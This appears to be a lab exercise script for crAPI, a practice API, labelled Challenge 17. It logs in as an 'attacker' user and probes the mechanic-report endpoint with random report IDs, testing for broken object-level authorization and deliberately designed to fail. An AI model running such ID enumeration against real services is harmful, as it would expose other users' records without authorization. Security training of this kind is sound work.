#!/usr/bin/env python3
"""Challenge 17: BOLA attempt on mechanic reports (unsuccessful - wrong report ID guesses)"""
import argparse, sys, time, random
from pathlib import Path
from typing import Optional, Dict, Any, Tuple
import requests, yaml

def load_config(path: str) -> dict:
    with open(path, "r") as f:
        return yaml.safe_load(f)

def login(base_url: str, email: str, password: str, timeout: float = 15) -> Optional[str]:
    try:
        r = requests.post(f"{base_url.rstrip('/')}/identity/api/auth/login",
                          json={"email": email, "password": password}, timeout=timeout)
        return r.json().get("token") or r.json().get("access_token")
    except:
        return None

def get_vehicles(base_url: str, token: str, timeout: float = 15) -> list:
    headers = {"Authorization": f"Bearer {token}"}
    try:
        r = requests.get(f"{base_url.rstrip('/')}/identity/api/v2/vehicle/vehicles", headers=headers, timeout=timeout).json()
        return r if isinstance(r, list) else r.get("vehicles") or []
    except:
        return []

def contact_mechanic(base_url: str, token: str, vin: str, timeout: float = 15) -> Optional[Dict[str, Any]]:
    headers = {"Authorization": f"Bearer {token}"}
    payload = {
        "mechanic_api": f"{base_url.rstrip('/')}/workshop/api/mechanic/receive_report",
        "mechanic_code": "TRAC_JHN",
        "number_of_repeats": 1,
        "problem_details": "BOLA attempt test",
        "repeat_request_if_failed": False,
        "vin": vin
    }
    try:
        return requests.post(f"{base_url.rstrip('/')}/workshop/api/merchant/contact_mechanic",
                             json=payload, headers=headers, timeout=timeout).json()
    except:
        return None

def get_mechanic_report(base_url: str, token: str, report_id: int, timeout: float = 15) -> Tuple[int, Optional[Dict[str, Any]]]:
    headers = {"Authorization": f"Bearer {token}"}
    try:
        r = requests.get(f"{base_url.rstrip('/')}/workshop/api/mechanic/mechanic_report",
                         headers=headers, params={"report_id": report_id}, timeout=timeout)
        try:
            body = r.json()
        except:
            body = None
        return r.status_code, body
    except:
        return 0, None

def extract_report_id(response: Dict[str, Any]) -> Optional[int]:
    if not response:
        return None
    rfm = response.get("response_from_mechanic_api") or {}
    return int(rfm.get("id")) if rfm.get("id") else None

def main():
    parser = argparse.ArgumentParser(description="Challenge 17: BOLA attempt on Mechanic Reports (unsuccessful)")
    parser.add_argument("--config", default="../crapi_config.yaml")
    parser.add_argument("--attacker-email", default="mike1@my.lab")
    parser.add_argument("--count", type=int, default=20, help="Number of guessed report IDs")
    parser.add_argument("--id-range", default="1000000-9999999", help="Random guess range (min-max), far from real IDs")
    args = parser.parse_args()

    cfg = load_config(Path(args.config))
    base_url = cfg["target"]["base_url"]
    password = cfg["known_users"]["password"]

    lo, hi = (int(x) for x in args.id_range.split("-"))

    print(f"[*] Challenge 17: BOLA attempt on Mechanic Reports (unsuccessful)\n[*] Target: {base_url}\n" + "-"*60)

    token = login(base_url, args.attacker_email, password)
    if not token:
        print("[!] Login failed"); sys.exit(1)
    print("[+] Logged in")
    time.sleep(0.5)

    vehicles = get_vehicles(base_url, token)
    if not vehicles:
        print("[!] No vehicles found"); sys.exit(1)

    vin = vehicles[0].get("vin")
    contact_resp = contact_mechanic(base_url, token, vin)
    own_report_id = extract_report_id(contact_resp)
    if own_report_id:
        print(f"[+] Created own report: ID={own_report_id}")
        status, body = get_mechanic_report(base_url, token, own_report_id)
        print(f"[+] Sanity check: own report {own_report_id} -> HTTP {status} "
              f"({'accessible' if status == 200 else 'not accessible'})")
    else:
        print("[!] Could not create own report; proceeding with ID guesses only")
    time.sleep(1)

    guesses = [random.randint(lo, hi) for _ in range(args.count)]

    print(f"\n[!] BOLA ATTEMPT: probing mechanic reports with {len(guesses)} guessed report IDs...")
    print("-"*60)

    success = 0
    results: Dict[int, int] = {}
    for i, rid in enumerate(guesses, 1):
        status, body = get_mechanic_report(base_url, token, rid)
        results[status] = results.get(status, 0) + 1
        if status == 200 and body and body.get("id"):
            success += 1
            owner = ((body.get("vehicle") or {}).get("owner") or {})
            user = owner.get("email") or body.get("user_email") or "unknown"
            print(f"[+] Guess {i}/{len(guesses)} report {rid} -> HTTP 200 UNAUTHORIZED ACCESS owner={user}")
        else:
            msg = (body or {}).get("message", "") if isinstance(body, dict) else ""
            print(f"[.] Guess {i}/{len(guesses)} report {rid} -> HTTP {status} {msg}")
        time.sleep(0.3)

    print("-"*60)
    print(f"[*] Attempts: {len(guesses)} | Responses: {results}")
    if success:
        print(f"[+] WARNING: {success} guessed IDs resolved to real reports (BOLA vulnerable)")
    else:
        print("[!] BOLA ATTEMPT UNSUCCESSFUL: no guessed ID matched a real report")
        print("[!] No other user's mechanic reports were accessed")

if __name__ == "__main__":
    main()
